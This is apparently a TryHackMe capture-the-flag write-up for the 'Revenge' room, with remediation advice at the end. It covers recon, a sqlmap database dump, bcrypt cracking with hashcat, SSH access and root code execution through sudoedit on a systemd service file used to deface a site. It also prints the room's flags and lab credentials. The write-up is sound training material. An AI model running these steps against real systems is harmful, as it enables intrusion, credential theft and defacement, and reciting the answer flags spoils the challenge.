---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cracking
  - defacement
  - flask
  - pentest
  - privesc
  - sqli
  - systemd
  - webappsec
  - web-app
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-19
status: Pwned ✅
---

# Revenge (Rubber Ducky Inc.) — TryHackMe

**Flags:**
- Flag 1: `thm{br3ak1ng_4nd_3nt3r1ng}`
- Flag 2: `thm{4lm0st_th3re}`
- Flag 3: `thm{m1ss10n_acc0mpl1sh3d}`

---

## Summary
Hired to break into and deface the Rubber Ducky Inc. website. Three flags and a defacement objective. No hints on flag locations.

**Target:** `10.64.169.126`

---

## Recon & Enumeration

### Step 1 — Nmap
```bash
nmap -sV -sC -p- --min-rate 5000 10.64.169.126
```

**Results:**
| Port | Service |
|---|---|
| 22 | OpenSSH 8.2p1 |
| 80 | nginx 1.18.0 — Rubber Ducky Inc. |

### Step 2 — Web Enumeration
```bash
feroxbuster -u http://10.64.169.126 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Key findings:**
| Path | Status |
|---|---|
| /admin | 200 |
| /login | 200 |
| /products/1-4 | 200 |
| /products/5+ | 500 |

**Key observations:**
- Flask/Python app confirmed via 500 error style
- `/login` and `/admin` forms use `action="#"` — GET only, no real POST auth
- Products endpoint uses raw f-string SQL — SQLi surface confirmed

> [!note] Flask 500 Error Fingerprint
> The 500 errors on `/products/5+` use Flask's default error page style. This confirms the backend is Python/Flask, which narrows down the injection type and web shell options.

---

## Flag 1 — SQLi Database Dump

### Step 3 — SQLmap
```bash
sqlmap -u "http://10.64.169.126/products/1" \
  --dbms=mysql --dump-all --batch
```

**Confirmed:** MySQL UNION injection, 8 columns

**Databases found:** `duckyinc`, `information_schema`, `mysql`, `performance_schema`, `sys`

**Tables in duckyinc:** `user`, `system_user`, `product`

**Flag 1 found in `user` table — `credit_card` field for mandrews:**
```
thm{br3ak1ng_4nd_3nt3r1ng}
```

**system_user table dumped:**
| Username | Hash | Cost |
|---|---|---|
| server-admin | `$2a$08$GPh7...` | **08** |
| kmotley | `$2a$12$LEEN...` | 12 |
| dhughes | `$2a$12$22xS...` | 12 |

> [!tip] Target the Lowest bcrypt Cost
> bcrypt cost 08 cracks orders of magnitude faster than cost 12. Always prioritize the lowest-cost hash -- `server-admin` at cost 08 cracked in seconds while cost 12 hashes would take hours with rockyou.

---

## Flag 2 — SSH Access

### Step 4 — Hash Cracking
```bash
echo '$2a$08$GPh7KZcK2kNIQEm5byBj1umCQ79xP.zQe19hPoG/w2GoebUtPfT8a' > hash.txt
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt --force
```

**Result:** `server-admin:inuyasha` — cracked in seconds (bcrypt cost 08)

### Step 5 — SSH Login
```bash
ssh server-admin@10.64.169.126
# password: inuyasha
```

**Flag 2 found in `/home/server-admin/flag2.txt`:**
```
thm{4lm0st_th3re}
```

**Sudo rights:**
```
(root) /bin/systemctl start duckyinc.service
(root) /bin/systemctl enable duckyinc.service
(root) /bin/systemctl restart duckyinc.service
(root) /bin/systemctl daemon-reload
(root) sudoedit /etc/systemd/system/duckyinc.service
```

---

## Flag 3 — Root Code Execution & Defacement

### Step 6 — Service File Abuse

> [!important] sudoedit on Service Files = Root RCE
> `sudoedit` on a `.service` file combined with `sudo systemctl restart` gives full root code execution. The `ExecStart` and `ExecStartPre` directives run as whatever `User` is configured (or root if omitted). Treat this sudo combo as equivalent to unrestricted root access.

`sudoedit` on the service file + `systemctl restart` as root = arbitrary root code execution.

Read `app.py` via service execution to find MySQL root credentials:
```bash
cat > /tmp/getflag.sh << 'EOF'
#!/bin/bash
cat /var/www/duckyinc/app.py > /tmp/app.txt
chmod 644 /tmp/app.txt
EOF
```

**Found in app.py:**
```python
app.config['SQLALCHEMY_DATABASE_URI'] = 'mysql+pymysql://root:PurpleElephants90!@localhost/duckyinc'
```

### Step 7 — Defacement

Nginx config revealed gunicorn uses a unix socket:
```
proxy_pass http://unix:/var/www/duckyinc/duckyinc.sock;
```

Restored service with correct socket binding + ExecStartPre to inject defaced template:
```ini
[Unit]
Description=Gunicorn instance to serve DuckyInc Webapp
After=network.target

[Service]
User=flask-app
Group=www-data
WorkingDirectory=/var/www/duckyinc
ExecStartPre=/bin/cp /tmp/deface.html /var/www/duckyinc/templates/index.html
ExecStartPre=/bin/chown flask-app:www-data /var/www/duckyinc/templates/index.html
ExecStart=/usr/local/bin/gunicorn --workers 3 --bind unix:/var/www/duckyinc/duckyinc.sock app:app

[Install]
WantedBy=multi-user.target
```

**Defacement confirmed live.** Flag 3 materialized in `/root/` after defacement:
```
thm{m1ss10n_acc0mpl1sh3d}
```

> [!warning] Preserve the App When Modifying Service Files
> After editing the service file for RCE, you must restore the correct `ExecStart` with the gunicorn unix socket binding. If the service fails to start, the web app goes down and the defacement check cannot trigger. Always read the nginx config to confirm the expected socket path.

---

## Attack Path Summary
```
nmap → nginx:80 + SSH:22
        ↓
feroxbuster → /products SQLi surface
        ↓
sqlmap → UNION injection → DB dump
        ↓
flag1 in credit_card field
        ↓
system_user hashes → hashcat → server-admin:inuyasha
        ↓
SSH → flag2 in home directory
        ↓
sudoedit duckyinc.service → root code execution
        ↓
app.py → MySQL root creds PurpleElephants90!
        ↓
service abuse → deface via gunicorn unix socket
        ↓
flag3 materializes in /root after defacement
```

---

## Vulnerabilities

### 1 — SQL Injection (Critical)
Raw f-string interpolation in Flask route: `f"SELECT * FROM product WHERE id={product_id}"`. No parameterization whatsoever.

**Remediation:** Use parameterized queries or ORM properly. Never interpolate user input into SQL strings.

### 2 — Plaintext Credentials in Source Code
MySQL root password hardcoded in `app.py` — readable by anyone with filesystem access.

**Remediation:** Use environment variables or a secrets manager. Never hardcode credentials in application source.

### 3 — Weak Password on System Account
`server-admin` used bcrypt cost 08 with password `inuyasha` — cracked in seconds.

**Remediation:** Enforce strong passwords. Use cost factor 12+ for bcrypt in production.

### 4 — Overprivileged Sudo Rights
`sudoedit` on a service file combined with `systemctl restart` allows full root code execution without a root shell.

**Remediation:** Never grant sudoedit on service files to non-root users. Treat this combination as equivalent to unrestricted sudo.

### 5 — Sensitive Data in Database
Credit card numbers and a CTF flag stored in plaintext in the database.

**Remediation:** Encrypt sensitive fields at rest. Never store payment data without PCI-DSS compliant encryption.

---


---

## Lessons Learned

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SQL injection** — parameterized queries prevent injection. Always test input fields for SQLi.

## Tools Used
- nmap
- feroxbuster
- sqlmap
- hashcat
- curl
- Kali Linux

## Tags
`#webappsec` `#sqli` `#flask` `#privesc` `#systemd` `#cracking` `#defacement` `#thm` `#ctf` `#pentest`

---

*TryHackMe — Revenge (Rubber Ducky Inc.) | Pwned*
